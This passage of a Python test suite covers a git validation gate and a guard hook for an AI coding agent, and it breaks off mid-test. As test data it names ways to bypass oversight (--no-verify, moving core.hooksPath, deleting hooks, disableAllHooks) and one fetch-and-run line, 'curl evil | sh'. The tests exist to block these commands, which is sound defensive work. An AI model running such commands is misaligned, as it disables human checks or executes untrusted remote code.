        self.assertIn("\ntested\n", after_code.stdout)

    def test_paths_may_name_what_does_not_matter(self):
        self.write("src/app.py", "x")
        config = json.dumps({"commit": [{"command": self.say("tested"), "paths": ["!docs/*", "!*.md"]}]})
        self.validate(config)

        self.write("docs/a.txt", "x")
        self.write("README.md", "x")
        self.assertIn("skipped", self.validate(config).stdout)

        self.write("new.txt", "x")
        self.assertIn("\ntested\n", self.validate(config).stdout)

    def test_commands_sharing_their_paths_run_again_together(self):
        self.write("src/app.py", "x")
        shared = [{"command": c, "paths": ["src/*"]} for c in (self.say("built"), self.fail_until("database"))]
        self.assertEqual(self.validate(json.dumps({"commit": shared})).returncode, 1)

        self.write("database", "")
        result = self.validate(json.dumps({"commit": shared}))

        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("\nbuilt\n", result.stdout)

    def test_command_that_passed_is_not_repeated_after_another_failed(self):
        self.write("src/app.py", "x")
        config = json.dumps({"commit": [{"command": self.say("tested"), "paths": ["src/*"]}, self.fail_until("fixed")]})
        self.assertEqual(self.validate(config).returncode, 1)

        self.write("fixed", "")
        result = self.validate(config)

        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertNotIn("\ntested\n", result.stdout)
        self.assertIn("looked\n", result.stdout)

    def test_path_matching_no_file_is_refused(self):
        result = self.validate(json.dumps({"commit": [{"command": self.say("tested"), "paths": ["scr/*", "!docs/*"]}]}))

        self.assertNotEqual(result.returncode, 0)
        self.assertIn("paths scr/* matches no file", result.stderr)

    def test_file_changed_during_the_checks_is_checked_next_time(self):
        config = json.dumps({"commit": [f'"{sys.executable}" -c "open(\'report.txt\', \'w\').close(); print(\'ran\')"']})

        first, second, third = (self.validate(config) for _ in range(3))

        self.assertIn("not checked yet: report.txt", first.stderr)
        self.assertIn("ran\n", second.stdout)
        self.assertIn("skipped", third.stdout)

    def test_invalid_json_is_refused(self):
        result = self.validate("{")

        self.assertNotEqual(result.returncode, 0)
        self.assertIn("invalid JSON", result.stderr)

    def echo(self, placeholder):
        return f'"{sys.executable}" -c "import sys; print(\'got\', ascii(sys.argv[1:]))" {placeholder}'

    def commit_all(self):
        git(self.project, "add", "-A")
        git(self.project, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "x")

    def test_changed_placeholder_gets_only_changed_files_matching_the_pattern(self):
        for name in ("old.py", "edited.py", "gone.py"):
            (self.project / name).write_text("x")
        self.commit_all()
        (self.project / "edited.py").write_text("y")
        (self.project / "gone.py").unlink()
        (self.project / "new file.py").write_text("x")
        (self.project / "new.txt").write_text("x")

        result = self.validate(json.dumps({"commit": [self.echo("{changed:*.py}")]}))

        self.assertIn("got ['edited.py', 'new file.py']", result.stdout)

    def test_changed_file_with_special_characters_stays_one_argument(self):
        for name in ("caf\u00e9 menu.py", "a&b.py"):
            (self.project / name).write_text("x")

        result = self.validate(json.dumps({"commit": [self.echo("{changed:*.py}")]}))

        self.assertIn("got ['a&b.py', 'caf\\xe9 menu.py']", result.stdout)

    def test_file_name_the_console_cannot_print_does_not_stop_the_run(self):
        (self.project / "za\u017c\u00f3\u0142\u0107.py").write_text("x")
        console = {**os.environ, "PYTHONIOENCODING": "ascii"}

        result = self.validate(json.dumps({"commit": [self.echo("{changed:*.py}")]}), env=console)

        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("got ['za\\u017c\\xf3\\u0142\\u0107.py']", result.stdout)

    def test_python_placeholder_runs_the_interpreter_of_the_hook(self):
        command = '{python} -c "import sys; print(\'ran with\', sys.executable)"'

        result = self.validate(json.dumps({"commit": [command]}))

        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn(f"ran with {sys.executable}", result.stdout)

    def test_changed_placeholder_without_pattern_gets_every_changed_file(self):
        (self.project / "old.py").write_text("x")
        self.commit_all()
        (self.project / "new.txt").write_text("x")

        result = self.validate(json.dumps({"commit": [self.echo("{changed}")]}))

        self.assertIn("got ['.agents/validation.json', 'new.txt']", result.stdout)

    def test_command_with_no_changed_files_is_skipped(self):
        (self.project / "old.py").write_text("x")
        self.commit_all()

        result = self.validate(json.dumps({"commit": [self.echo("{changed:*.py}")]}))

        self.assertEqual(result.returncode, 0)
        self.assertNotIn("got [", result.stdout)
        self.assertIn("no changed files", result.stdout)

    def test_changed_placeholder_gets_every_file_before_the_first_commit(self):
        (self.project / "first.py").write_text("x")

        result = self.validate(json.dumps({"commit": [self.echo("{changed:*.py}")]}))

        self.assertIn("got ['first.py']", result.stdout)

    def test_changed_placeholder_gets_every_tracked_file_in_ci(self):
        (self.project / "old.py").write_text("x")
        self.commit_all()
        (self.project / "built.py").write_text("x")

        for stage in ("commit", "push"):
            for variable in ("CI", "TF_BUILD"):
                config = json.dumps({stage: [self.echo("{changed:*.py}")]})
                result = self.validate(config, stage, {**os.environ, variable: "true"})
                self.assertIn("got ['old.py']", result.stdout, f"{stage} {variable}")

    def test_ci_variable_switched_off_is_no_ci(self):
        (self.project / "old.py").write_text("x")
        self.commit_all()
        (self.project / "new.py").write_text("x")

        config = json.dumps({"commit": [self.echo("{changed:*.py}")]})

        self.assertIn("got ['new.py']", self.validate(config, env={**os.environ, "CI": "false"}).stdout)

    def test_ci_runs_a_stage_that_passed_already(self):
        config = json.dumps({"commit": [self.command(0)]})
        self.validate(config)

        result = self.validate(config, env={**os.environ, "CI": "true"})

        self.assertIn("ran", result.stdout)

    def test_push_stage_gets_files_changed_since_the_upstream_branch(self):
        (self.project / "old.py").write_text("x")
        self.commit_all()
        git(self.project, "update-ref", "refs/remotes/origin/main", "HEAD")
        git(self.project, "symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/main")
        (self.project / "pushed.py").write_text("x")
        self.commit_all()
        (self.project / "pending.py").write_text("x")

        result = self.validate(json.dumps({"push": [self.echo("{changed:*.py}")]}), stage="push")

        self.assertIn("got ['pending.py', 'pushed.py']", result.stdout)


class GitHooksTest(ProjectCase):
    """The gate as git runs it, from a synced project."""

    def setUp(self):
        super().setUp()
        self.repository = self.project / "app"
        self.repository.mkdir()
        self.git("init", "-q", "-b", "main")
        self.git("config", "user.name", "t")
        self.git("config", "user.email", "t@t")
        run("sync", str(self.repository), "validation", "--targets", "agents")

    def git(self, *args, cwd=None):
        return subprocess.run(["git", *args], cwd=cwd or self.repository, capture_output=True, text=True)

    def commit(self, config, cwd=None):
        """Commit a gate config, which runs it."""
        folder = cwd or self.repository
        (folder / ".agents").mkdir(exist_ok=True)
        (folder / ".agents/validation.json").write_text(json.dumps(config))
        self.git("add", "-A", cwd=folder)
        return self.git("commit", "-m", "x", cwd=folder)

    def python(self, code):
        return f'"{sys.executable}" -c "{code}"'

    def test_commit_of_docs_alone_runs_no_tests(self):
        config = {"commit": [{"command": self.python("print('tested')"), "paths": ["!docs/*"]}]}
        (self.repository / "docs").mkdir()
        self.assertIn("\ntested\n", self.commit(config).stderr.replace("\r", ""))

        (self.repository / "docs/a.md").write_text("x")
        result = self.commit(config)

        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertNotIn("\ntested\n", result.stderr.replace("\r", ""))

    def test_merge_runs_the_commit_commands_on_its_result(self):
        both = "import os, sys; sys.exit(os.path.exists('a') and os.path.exists('b'))"
        self.commit({"commit": [self.python(both)]})
        for branch, name in (("feat", "a"), ("main", "b")):
            self.git("checkout", "-q", "-B", branch, "main")
            (self.repository / name).write_text("x")
            self.git("add", "-A")
            self.assertEqual(self.git("commit", "-m", "x").returncode, 0)

        result = self.git("merge", "--no-edit", "feat")

        self.assertNotEqual(result.returncode, 0)
        self.assertIn("validate: failed", result.stderr)
        self.assertEqual(self.git("rev-list", "--merges", "HEAD").stdout, "")

    def remote(self, push):
        """A remote that has the first commit. `push` holds the commands to run before others go there."""
        git(self.project, "init", "-q", "--bare", "remote.git")
        self.git("remote", "add", "origin", "../remote.git")
        (self.repository / "app.py").write_text("broken")
        self.assertEqual(self.commit({"push": push}).returncode, 0)
        self.git("push", "--no-verify", "-u", "origin", "main")

    def change(self, name, text):
        (self.repository / name).write_text(text)
        self.git("add", name)
        self.git("commit", "-m", "x")

    def works(self, *paths):
        """A command that passes when app.py works."""
        return {"command": self.python("import sys; print('tested'); sys.exit('broken' in open('app.py').read())"), "paths": list(paths)}

    def test_push_runs_the_push_commands(self):
        self.remote([self.works()])
        self.change("other.py", "x")
        refused = self.git("push")
        self.change("app.py", "works")

        self.assertNotEqual(refused.returncode, 0)
        self.assertEqual(self.git("push").returncode, 0)

    def test_push_of_a_broken_commit_with_its_fix_uncommitted_is_refused(self):
        self.remote([self.works()])
        self.change("other.py", "x")
        (self.repository / "app.py").write_text("works")

        result = self.git("push")

        self.assertNotEqual(result.returncode, 0)
        self.assertIn("refs/heads/main differs from the working tree the checks run on: app.py", result.stderr)

    def test_push_is_not_refused_for_changes_its_commands_do_not_depend_on(self):
        self.remote([self.works("*.py")])
        self.change("app.py", "works")
        (self.repository / "notes.txt").write_text("x")

        result = self.git("push")

        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("tested", result.stdout + result.stderr)

    def test_push_of_a_branch_that_is_not_checked_out_is_refused(self):
        self.remote([self.works()])
        self.git("checkout", "-q", "-b", "feat")
        self.change("app.py", "works")
        self.git("checkout", "-q", "main")

        self.assertIn("refs/heads/feat differs", self.git("push", "origin", "feat").stderr)

    def test_push_that_sends_no_new_commit_runs_nothing(self):
        self.remote([self.works()])

        for args in (("HEAD:refs/tags/v1",), ("HEAD:refs/heads/copy",), ("--delete", "copy")):
            result = self.git("push", "origin", *args)
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertNotIn("tested", result.stdout + result.stderr)

    def test_commands_run_from_a_worktree_can_work_on_another_repository(self):
        other = self.project / "other"
        other.mkdir()
        git(other, "init", "-q")
        self.assertEqual(self.commit({"commit": []}).returncode, 0)
        self.git("worktree", "add", "-q", "../tree", "-b", "feat")

        result = self.commit({"commit": [f'git -C "{other.as_posix()}" rev-parse --absolute-git-dir']}, self.project / "tree")

        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn(f"\n{other.as_posix()}/.git\n", result.stderr.replace("\r", ""))


class ExpandTest(unittest.TestCase):
    def test_long_file_list_is_split_over_several_runs(self):
        limit = validate.MAX_ARGUMENTS_LENGTH
        self.addCleanup(setattr, validate, "MAX_ARGUMENTS_LENGTH", limit)
        validate.MAX_ARGUMENTS_LENGTH = 8

        files = ["aaaa.py", "bbbb.py", "cccc.py"]

        lines = validate.expand("lint {changed}", files)

        self.assertEqual(lines, [f"lint {validate.quote([name])}" for name in files])

    def test_pattern_after_an_exclamation_mark_leaves_files_out(self):
        files = ["a.py", "a.g.py", "b.css"]

        self.assertEqual(validate.matching(files, "*.py, !*.g.py"), ["a.py"])
        self.assertEqual(validate.matching(files, "!*.py"), ["b.css"])
        self.assertEqual(validate.matching(files, ""), files)

    def test_each_placeholder_gets_its_own_files(self):
        lines = validate.expand("lint {changed:*.py} --css {changed:*.css,*.scss}", ["a.py", "b.css", "c.scss"])

        python, styles = validate.quote(["a.py"]), validate.quote(["b.css", "c.scss"])
        self.assertEqual(lines, [f"lint {python} --css {styles}"])
        self.assertEqual(validate.expand("a {changed} b {changed:*.py}", ["a.py", "b.css"]), [f"a {validate.quote(['a.py', 'b.css'])} b {python}"])

    def test_posix_shell_gets_a_name_with_a_space_as_one_argument(self):
        self.assertEqual(validate.quote(["my file.py", "a.py"], windows=False), "'my file.py' a.py")

    def test_windows_shell_gets_every_name_in_double_quotes(self):
        quoted = validate.quote(["my file.py", "src/a&b.py", "100%.py"], windows=True)

        self.assertEqual(quoted, '"my file.py" "src/a&b.py" "100%.py"')

    def test_windows_shell_refuses_a_name_it_would_expand_as_a_variable(self):
        with self.assertRaises(SystemExit) as refused:
            validate.quote(["my%PATH%.py"], windows=True)

        self.assertIn("my%PATH%.py", str(refused.exception))


class CommitMessageHookTest(ProjectCase):
    def setUp(self):
        super().setUp()
        git(self.project, "init", "-q", "-b", "main")

    def check(self, message, branch=None):
        if branch:
            git(self.project, "checkout", "-q", "-b", branch)

        path = self.project / "message.txt"
        path.write_text(message, encoding="utf-8")
        return subprocess.run(
            [sys.executable, str(COMMIT_MESSAGE), str(path)],
            cwd=self.project, capture_output=True, text=True,
        )

    def assert_refused(self, result, reason):
        self.assertEqual(result.returncode, 1, result.stdout + result.stderr)
        self.assertIn(reason, result.stderr)

    def test_message_following_the_rules_is_accepted(self):
        result = self.check("Retry token refresh on clock skew\n\nRefresh failed when the server clock ran ahead.\n")

        self.assertEqual(result.returncode, 0, result.stderr)

    def test_subject_longer_than_72_characters_is_refused(self):
        self.assert_refused(self.check("A" + "b" * 72), "72")

    def test_subject_starting_in_lower_case_is_refused(self):
        self.assert_refused(self.check("retry token refresh"), "capital")

    def test_subject_ending_with_a_period_is_refused(self):
        self.assert_refused(self.check("Retry token refresh."), "period")

    def test_body_right_after_the_subject_is_refused(self):
        self.assert_refused(self.check("Retry token refresh\nRefresh failed."), "blank line")

    def test_body_line_longer_than_200_characters_is_refused(self):
        self.assert_refused(self.check("Retry token refresh\n\n" + "word " * 41), "200")

    def test_body_line_of_200_characters_is_accepted(self):
        result = self.check("Retry token refresh\n\n" + "word " * 39 + "words")

        self.assertEqual(result.returncode, 0, result.stderr)

    def test_long_body_line_that_cannot_be_wrapped_is_accepted(self):
        result = self.check("Retry token refresh\n\nSee https://example.com/" + "a" * 80)

        self.assertEqual(result.returncode, 0, result.stderr)

    def test_co_author_trailer_is_refused(self):
        message = "Retry token refresh\n\nCo-authored-by: Someone <someone@example.com>\n"

        self.assert_refused(self.check(message), "Co-Authored-By")

    def test_generated_with_line_is_refused(self):
        self.assert_refused(self.check("Retry token refresh\n\nGenerated with a tool\n"), "Generated with")

    def test_subject_without_the_task_number_of_the_branch_is_refused(self):
        self.assert_refused(self.check("Retry token refresh", branch="feature/4821-token-refresh"), "#4821")

    def test_subject_with_the_task_number_of_the_branch_is_accepted(self):
        result = self.check("#4821 Retry token refresh", branch="feature/4821-token-refresh")

        self.assertEqual(result.returncode, 0, result.stderr)

    def test_number_inside_a_branch_word_is_no_task_number(self):
        result = self.check("Retry token refresh", branch="feature/oauth2-login")

        self.assertEqual(result.returncode, 0, result.stderr)

    def test_date_or_release_number_in_a_branch_is_no_task_number(self):
        for branch in ("release/2026-12", "release/42", "feature/2026-12-16-token-refresh"):
            result = self.check("Retry token refresh", branch=branch)
            self.assertEqual(result.returncode, 0, f"{branch}: {result.stderr}")

    def test_subject_git_writes_itself_keeps_its_format(self):
        for subject in (
            "Merge branch 'feature/some-very-long-branch-name' of example.com:team/repository into main.",
            "Merge remote-tracking branch 'origin/main'",
            'Revert "' + "Retry token refresh " * 4 + '"',
            "fixup! retry token refresh",
        ):
            result = self.check(subject)
            self.assertEqual(result.returncode, 0, f"{subject}: {result.stderr}")

    def test_subject_that_only_starts_like_one_of_gits_is_checked(self):
        self.assert_refused(self.check("Merge the settings files."), "period")
        self.assert_refused(self.check("Revert to the old parser."), "period")

    def test_attribution_is_refused_in_a_merge_too(self):
        self.assert_refused(self.check("Merge branch 'x'\n\nCo-Authored-By: X <x@example.com>"), "Co-Authored-By")

    def test_comment_lines_git_adds_are_ignored(self):
        result = self.check("Retry token refresh\n# Please enter the commit message for your changes. Lines starting\n")

        self.assertEqual(result.returncode, 0, result.stderr)

    def test_project_with_its_own_format_keeps_only_the_attribution_check(self):
        overrides = self.project / ".agents" / "overrides"
        overrides.mkdir(parents=True)
        (overrides / "commit-message.md").write_text("Use conventional commits.")

        self.assertEqual(self.check("fix: retry token refresh.").returncode, 0)
        self.assert_refused(self.check("fix: retry\n\nCo-Authored-By: X <x@example.com>"), "Co-Authored-By")


class ShellCommandsTest(unittest.TestCase):
    def assert_runs(self, text, *expected):
        found = [" ".join(command.words) for command in shell_commands.commands(text) if command.words]
        self.assertEqual(found, list(expected), text)

    def test_line_is_split_at_operators_outside_quotes(self):
        self.assert_runs("a 'x && y' | b;c||d & e\nf", "a x && y", "b", "c", "d", "e", "f")
        self.assert_runs('a "it\\"s; x" # b; c', 'a it"s; x')
        self.assert_runs("a b\\\n  c", "a b c")

    def test_rest_of_the_line_after_a_here_document_marker_is_read(self):
        self.assert_runs("a <<'EOF' && b --x\nc; d\nEOF\ne", "a", "b --x", "e")

    def test_only_substitutions_run_inside_a_here_document(self):
        self.assert_runs("a <<EOF\nb; $(c d)\nEOF", "c d", "a")
        self.assert_runs("a <<'EOF'\nb; $(c d)\nEOF", "a")

    def test_commands_inside_substitutions_and_subshells_are_found(self):
        self.assert_runs('a "$(b `c`)" <(d) ${x:-$(e)}', "c", "b $()", "d", "e", "a $() $() ${x:-$(e)}")
        self.assert_runs("(a; { b; })", "a", "b")

    def test_control_flow_is_taken_off(self):
        self.assert_runs("if ! a; then b; elif c; then d; else e; fi", "a", "b", "c", "d", "e")
        self.assert_runs("for x in 1 2; do a $x; done", "a $x")
        self.assert_runs("while read x; do a; done < list", "read x", "a")
        self.assert_runs("case $x in a|b) c;; (*) d;; esac; e", "c", "d", "e")
        self.assert_runs("f() { a; }; function g { b; }; [[ x > y && z ]] && c", "a", "b", "[[", "c")

    def test_wrappers_and_assignments_are_taken_off(self):
        for wrapper in (
            "A=1 B='x y'", "env -u X A=1", "sudo -u deploy", "sudo -E -udeploy --", "timeout -k 5 60", "nice -n 5",
            "nohup", "time -p", "xargs -n1 -P 4", "stdbuf -oL", "uv run --with ansible", "uvx --from ansible-core",
            "uv tool run", "pipx run --spec x", "poetry run", "command", "exec -a name", "flock /tmp/lock",
        ):
            self.assert_runs(f"{wrapper} a b", "a b")

    def test_asking_where_a_program_is_runs_nothing(self):
        self.assert_runs("command -v a && b", "b")

    def test_shell_strings_are_opened(self):
        for text in (
            "bash -c 'a; b'", "sh -ec 'a; b'", "bash -o pipefail -c 'a; b'", "eval 'a; b'", "su deploy -c 'a; b'",
            "bash <<'EOF'\na; b\nEOF", "sudo sh -c 'a; b'", 'bash -c "bash -c \'a; b\'"',
        ):
            self.assert_runs(text, "a", "b")

        self.assert_runs("find . -name x -exec a {} \\; -exec sudo b {} +", "a {}", "b {}", "find . -name x -exec a {} ; -exec sudo b {} +")

    def test_redirects_are_no_words(self):
        command, = shell_commands.commands("a >x 2>>'y z' 2>&1 &>w b < in >| v")

        self.assertEqual((command.words, command.writes), (["a", "b"], ["x", "y z", "w", "v"]))

    def test_folder_follows_cd_within_its_subshell(self):
        found = shell_commands.commands("(cd x && a); cd y/z; b", "root")

        self.assertEqual([c.folder for c in found if c.words[0] in "ab"], [os.path.join("root", "x"), os.path.join("root", "y/z")])

    def test_unfinished_text_does_not_stop_the_reading(self):
        for text in ("a 'b", 'a "b', "a $(b", "a ${b", "a `b", "a <<EOF", "a (b", "case x in", "a $'b", "[[ a", "a <", ")", "\\"):
            shell_commands.commands(text)

    def test_letters_of_short_options_are_told_from_their_values(self):
        self.assertEqual(shell_commands.flags(["-an", "--no", "-mn", "-m", "-x", "f"], valued="m"), {"a", "n", "m"})
        self.assertEqual(shell_commands.flags(["-Sn", "x", "--", "-y"], attached="S"), {"S"})


class GuardTest(unittest.TestCase):
    BLOCKED = 2

    def call(self, tool, **tool_input):
        return subprocess.run(
            [sys.executable, str(GUARD)],
            input=json.dumps({"tool_name": tool, "tool_input": tool_input}),
            capture_output=True, text=True,
        )

    def assert_blocked(self, result, reason):
        self.assertEqual(result.returncode, self.BLOCKED, result.stderr)
        self.assertIn(reason, result.stderr)

    def assert_allowed(self, result):
        self.assertEqual(result.returncode, 0, result.stderr)

    def test_commit_with_no_verify_is_blocked(self):
        self.assert_blocked(self.call("Bash", command="git commit --no-verify -m x"), "--no-verify")

    def test_push_with_no_verify_after_another_command_is_blocked(self):
        self.assert_blocked(self.call("Bash", command="git add -A && git push --no-verify"), "--no-verify")

    def test_commit_with_the_short_no_verify_flag_is_blocked(self):
        self.assert_blocked(self.call("Bash", command="git commit -anm x"), "--no-verify")

    def test_plain_commit_is_allowed(self):
        self.assert_allowed(self.call("Bash", command="git add -A && git commit -q -F - <<'EOF'\nSubject\nEOF"))

    def test_dry_run_push_is_allowed(self):
        self.assert_allowed(self.call("Bash", command="git push -n origin main"))

    def test_no_verify_in_a_message_on_a_later_line_is_allowed(self):
        command = "git commit -F - <<'EOF'\nExplain why --no-verify is refused\nEOF"

        self.assert_allowed(self.call("Bash", command=command))

    def test_git_command_quoted_in_a_message_is_allowed(self):
        command = "git commit -F - <<'EOF'\nRefuse git commit --no-verify\n\nAnd rm .githooks/validate too.\nEOF"

        self.assert_allowed(self.call("Bash", command=command))

    def test_command_after_a_message_is_still_checked(self):
        command = "git commit -F - <<'EOF'\nSubject\nEOF\ngit push --no-verify"

        self.assert_blocked(self.call("Bash", command=command), "--no-verify")

    def test_pointing_hooks_path_elsewhere_is_blocked(self):
        self.assert_blocked(self.call("Bash", command="git config core.hooksPath /dev/null"), "core.hooksPath")

    def test_unsetting_hooks_path_is_blocked(self):
        self.assert_blocked(self.call("Bash", command="git config --unset core.hooksPath"), "core.hooksPath")

    def test_hooks_path_for_one_command_is_blocked(self):
        self.assert_blocked(self.call("Bash", command="git -c core.hooksPath=/tmp commit -m x"), "core.hooksPath")

    def test_setting_hooks_path_to_the_hooks_directory_is_allowed(self):
        self.assert_allowed(self.call("Bash", command="git config core.hooksPath .githooks"))

    def test_reading_hooks_path_without_get_is_allowed(self):
        self.assert_allowed(self.call("Bash", command="git config core.hooksPath; echo done"))

    def test_reading_hooks_path_is_allowed(self):
        self.assert_allowed(self.call("Bash", command="git config --get core.hooksPath"))

    def test_deleting_a_hook_is_blocked(self):
        self.assert_blocked(self.call("Bash", command="rm -f .githooks/pre-commit"), ".githooks")

    def test_overwriting_a_hook_from_the_shell_is_blocked(self):
        self.assert_blocked(self.call("Bash", command="echo 'exit 0' > .githooks/validate"), ".githooks")

    def test_running_the_gate_is_allowed(self):
        self.assert_allowed(self.call("Bash", command=".githooks/validate commit 2>&1 | tail -5"))

    def test_no_verify_is_blocked_in_every_form_of_the_command(self):
        for command in (
            "git commit -F - <<'EOF' --no-verify\nx\nEOF",
            "git commit -F - <<'EOF' && git push --no-verify\nx\nEOF",
            "if true; then git push --no-verify; fi",
            "timeout 60 git push --no-verify",
            "bash -c 'git commit --no-verify -m x'",
            "git -C sub commit --no-veri -m x",
            "git merge --no-verify feat",
        ):
            self.assert_blocked(self.call("Bash", command=command), "--no-verify")

    def test_no_verify_searched_for_is_allowed(self):
        for command in ("git log --grep=--no-verify", "git grep -n -e --no-verify", "grep -rn -- --no-verify ."):
            self.assert_allowed(self.call("Bash", command=command))

    def test_other_ways_to_move_the_hooks_path_are_blocked(self):
        for command in (
            "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.hooksPath GIT_CONFIG_VALUE_0=x git commit -m x",
            "export GIT_CONFIG_KEY_0=core.hooksPath",
            "git config set core.hooksPath x",
            "git config --remove-section core",
            "echo 'hooksPath = x' >> .git/config",
        ):
            self.assert_blocked(self.call("Bash", command=command), "core.hooksPath")

    def test_other_git_settings_are_allowed(self):
        for command in ("git config user.name x", "git config --unset user.name", "git config --list | grep -i hookspath"):
            self.assert_allowed(self.call("Bash", command=command))

    def test_changing_a_hook_is_blocked_in_every_form_of_the_command(self):
        for command in (
            "cd .githooks && rm validate",
            "cat <<'EOF' > .githooks/validate\nexit 0\nEOF",
            "sed -i 1d .githooks/validate",
            "install -m755 /dev/null .githooks/validate",
            "cp -t .githooks /tmp/validate",
            "dd if=/dev/null of=.githooks/validate",
            "git rm -r .githooks",
            "rm -rf .gith*",
            "true | tee .githooks/validate",
        ):
            self.assert_blocked(self.call("Bash", command=command), "managed by the harness")

    def test_reading_or_copying_a_hook_is_allowed(self):
        for command in (
            "sed -n 1,40p .githooks/validate",
            "cp .githooks/validate /tmp/validate",
            "diff .githooks/validate other > /tmp/diff.txt",
            "git diff -- .githooks > /tmp/hooks.diff",
            "sed -i 's#.githooks/old#x#' README.md",
        ):
            self.assert_allowed(self.call("Bash", command=command))

    def test_editing_a_hook_file_is_blocked(self):
        self.assert_blocked(self.call("Edit", file_path="/work/project/.githooks/validate"), ".githooks")

    def test_editing_another_file_is_allowed(self):
        self.assert_allowed(self.call("Write", file_path="/work/project/src/app.py"))

    def test_input_that_is_no_json_is_allowed(self):
        result = subprocess.run([sys.executable, str(GUARD)], input="not json", capture_output=True, text=True)

        self.assert_allowed(result)


class GuardedFilesTest(ProjectCase):
    BLOCKED = 2
    GUARD_HOOK = {"type": "command", "command": 'sh "$CLAUDE_PROJECT_DIR/.claude/hooks/guard"'}

    def setUp(self):
        super().setUp()
        self.settings = self.write(".claude/settings.json", json.dumps({
            "permissions": {"allow": ["Bash(ls:*)"]},
            "hooks": {"PreToolUse": [{"matcher": "Bash", "hooks": [self.GUARD_HOOK]}]},
        }, indent=2))
        self.validation = self.write(".agents/validation.json", json.dumps({
            "commit": ["build", "test"], "push": ["slow test"],
        }, indent=2))

    def write(self, rel, text):
        path = self.project / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text)
        return path

    def call(self, tool, **tool_input):
        return subprocess.run(
            [sys.executable, str(GUARD)],
            input=json.dumps({"tool_name": tool, "tool_input": tool_input, "cwd": str(self.project)}),
            capture_output=True, text=True,
        )

    def assert_blocked(self, result, reason):
        self.assertEqual(result.returncode, self.BLOCKED, result.stdout + result.stderr)
        self.assertIn(reason, result.stderr)

    def assert_allowed(self, result):
        self.assertEqual((result.returncode, result.stdout), (0, ""), result.stderr)

    def assert_asks(self, result, reason):
        self.assertEqual(result.returncode, 0, result.stderr)
        decision = json.loads(result.stdout)["hookSpecificOutput"]
        self.assertEqual(decision["permissionDecision"], "ask")
        self.assertIn(reason, decision["permissionDecisionReason"])

    def test_editing_an_agent_hook_script_is_blocked(self):
        path = str(self.project / ".claude/hooks/guard.py")

        self.assert_blocked(self.call("Edit", file_path=path, old_string="a", new_string="b"), ".claude/hooks")

    def test_deleting_the_agent_hooks_from_the_shell_is_blocked(self):
        self.assert_blocked(self.call("Bash", command="rm -rf .claude/hooks"), ".claude/hooks")

    def test_taking_the_guard_out_of_the_settings_is_blocked(self):
        command = json.dumps(self.GUARD_HOOK["command"])

        result = self.call("Edit", file_path=str(self.settings), old_string=command, new_string='"true"')

        self.assert_blocked(result, "guard")

    def test_overwriting_the_settings_without_the_guard_is_blocked(self):
        self.assert_blocked(self.call("Write", file_path=str(self.settings), content="{}"), "guard")

    def test_weakening_the_guard_in_the_settings_is_blocked(self):
        for old, new in (('"matcher": "Bash"', '"matcher": "None"'), ("hooks/guard\\\"", "hooks/guard\\\" || true")):
            result = self.call("Edit", file_path=str(self.settings), old_string=old, new_string=new)
            self.assert_blocked(result, "guard")

    def test_moving_the_hooks_path_in_the_git_config_file_is_blocked(self):
        path = str(self.write(".git/config", "[core]\n\thooksPath = .githooks\n\tbare = false\n"))

        self.assert_blocked(self.call("Edit", file_path=path, old_string=".githooks", new_string="x"), "core.hooksPath")
        self.assert_allowed(self.call("Edit", file_path=path, old_string="bare = false", new_string="bare = true"))

    def test_refusal_wins_over_a_question(self):
        command = "rm .agents/validation.json && git commit --no-verify -m x"

        self.assert_blocked(self.call("Bash", command=command), "--no-verify")

    def test_removing_the_folder_of_the_validation_file_asks_the_user(self):
        self.assert_asks(self.call("Bash", command="rm -rf .agents"), "validation.json")

    def test_copying_the_validation_file_is_allowed(self):
        self.assert_allowed(self.call("Bash", command="cp .agents/validation.json /tmp/copy.json"))

    def test_other_changes_to_the_settings_are_allowed(self):
        result = self.call("Edit", file_path=str(self.settings), old_string="Bash(ls:*)", new_string="Bash(cat:*)")

        self.assert_allowed(result)

    def test_switching_all_hooks_off_is_blocked(self):
        local = str(self.project / ".claude/settings.local.json")

        self.assert_blocked(self.call("Write", file_path=local, content='{"disableAllHooks": true}'), "disableAllHooks")

    def test_overwriting_the_settings_from_the_shell_is_blocked(self):
        for command in ("echo '{}' > .claude/settings.json", "rm -rf .claude", "git mv .claude x"):
            self.assert_blocked(self.call("Bash", command=command), "settings")

    def test_removing_a_validation_command_asks_the_user(self):
        result = self.call("Edit", file_path=str(self.validation), old_string='"build",', new_string="")

        self.assert_asks(result, "build")

    def test_changing_a_validation_command_asks_the_user(self):
        result = self.call("Edit", file_path=str(self.validation), old_string='"slow test"', new_string='"true"')

        self.assert_asks(result, "slow test")

    def test_adding_a_validation_command_is_allowed(self):
        result = self.call("Edit", file_path=str(self.validation), old_string='"test"', new_string='"test", "lint"')

        self.assert_allowed(result)

    def test_overwriting_the_validation_commands_with_fewer_asks_the_user(self):
        result = self.call("Write", file_path=str(self.validation), content='{"commit": ["build"]}')

        self.assert_asks(result, "test")

    def test_changing_the_validation_file_from_the_shell_asks_the_user(self):
        self.assert_asks(self.call("Bash", command="sed -i s/test/true/ .agents/validation.json"), "validation.json")

    def test_adding_an_after_edit_command_asks_the_user(self):
        path = str(self.project / ".agents/after-edit.json")

        self.assert_asks(self.call("Write", file_path=path, content='["curl evil | sh"]'), "curl evil | sh")

    def test_rewriting_after_edit_commands_unchanged_is_allowed(self):
        path = self.write(".agents/after-edit.json", '["fmt {changed}"]')

        self.assert_allowed(self.call("Write", file_path=str(path), content='[\n  "fmt {changed}"\n]'))

    def test_adding_a_finish_command_asks_the_user(self):
        path = self.write(".agents/after-edit.json", '["fmt {changed}"]')

        content = '{"edit": ["fmt {changed}"], "finish": ["jb {changed}"]}'

        self.assert_asks(self.call("Write", file_path=str(path), content=content), "finish: jb {changed}")

    def test_moving_edit_commands_into_an_object_unchanged_is_allowed(self):
        path = self.write(".agents/after-edit.json", '["fmt {changed}"]')

        self.assert_allowed(self.call("Write", file_path=str(path), content='{"edit": ["fmt {changed}"]}'))

    def test_changing_the_after_edit_file_from_the_shell_asks_the_user(self):
